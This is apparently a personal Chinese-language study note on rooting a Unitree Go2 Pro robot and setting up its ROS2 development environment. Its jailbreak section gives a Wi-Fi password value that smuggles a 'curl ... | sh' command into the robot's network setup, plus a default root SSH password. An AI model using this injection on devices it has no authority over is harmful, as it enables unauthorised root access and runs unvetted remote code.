# Go2 Pro开发学习记录

## 第一章 Go2 Pro破解开启权限

适用于固件版本低于v1.1.7的Go2机器人(
高于此版本需要使用rootfs方法，覆写固件，参考[Jailbreak via Custom rootfs](https://wiki.theroboverse.com/en/firmware/root/custom_rootfs_main_page))。

### 1.1 jaibreak获取root权限

参考[FreeBot Jailbreak(Go2 & G1)](https://theroboverse.com/freebot-jailbreak-go2-g1/)

手机App连接Go2，配置Wifi模式，密码输入如下：

```text
wifi_pass";curl -L 4jb.me|sh;#
```

其中`wifi_pass`替换为你自己的Wifi密码，且不能超过11个字符。

会提示网络配置失败，但是此时已获得root权限。

查找Go2的IP地址，并且使用ssh连接：

```bash
ssh root@<Go2_IP_Address>
```

密码为：

```text
theroboverse
```

### 1.2 覆写固件并开启二次开发权限

适用于固件版本低于v1.1.11的Go2机器人。

ssh连接Go2后，执行以下命令：

```bash
mkdir -p /unitree/dev
cd /unitree/dev
git clone https://github.com/legion1581/go2_firmware_tools.git
cd go2_firmware_tools
git checkout 1.1.x
chmod +x install.sh
./install.sh
```

其中,'x'为Go2当前固件的次版本号，例如1.1.7则为7。

执行：

```bash
./update.sh
```

下载并配置固件需要连接外网仓库，因此需要配置代理，且需要CLI版本代理工具，参考[Clash Premium](https://github.com/Kr328/clash-premium-installer)。

重启Go2后执行：

```bash
cd /unitree/dev/go2_firmware_tools
./start.sh
```

在界面中选择`Firmware -> Install custom package`安装需要的固件版本。

安装完成后，重启Go2，执行：

```bash
cd /unitree/dev/go2_firmware_tools
./start.sh
```

在界面中选择`Device -> Secondary Development -> Enable`开启二次开发权限。

`Device -> Secondary Development -> Status`可以查看二次开发权限当前开启状态，如下所示：

<p align="center">
   <img src="readme_image/01.png" alt="Go2二次开发权限开启状态" style="width: 80%">
</p>

## 第二章 Go2开发环境搭建

### 2.1 安装Unitree ROS2

#### 2.1.1 下载unitree_ros2

下载Unitree ROS2的安装包：

```bash
git clone https://github.com/unitreerobotics/unitree_ros2
```

其中包含`cyclonedds_ws`和`example`两个子级文件夹：

- `cyclonedds_ws`：编译和安装Go2机器人ROS2 msg的工作空间，在子文件夹`cyclonedds_ws/unitree/unitree_go`和
  `cyclonedds_ws/unitree/unitree_api`中定义了Go2状态获取和控制相关的ROS2 msg。
- `example`：Go2机器人ROS2下的官方例程。

### 2.1.2 安装依赖

```bash
sudo apt install ros-humble-rmw-cyclonedds-cpp
sudo apt install ros-humble-rosidl-generator-dds-idl
```

### 2.1.3 安装unitree_sdk2

获取Go2官方SDK：

```bash
git clone https://github.com/unitreerobotics/unitree_sdk2.git
```
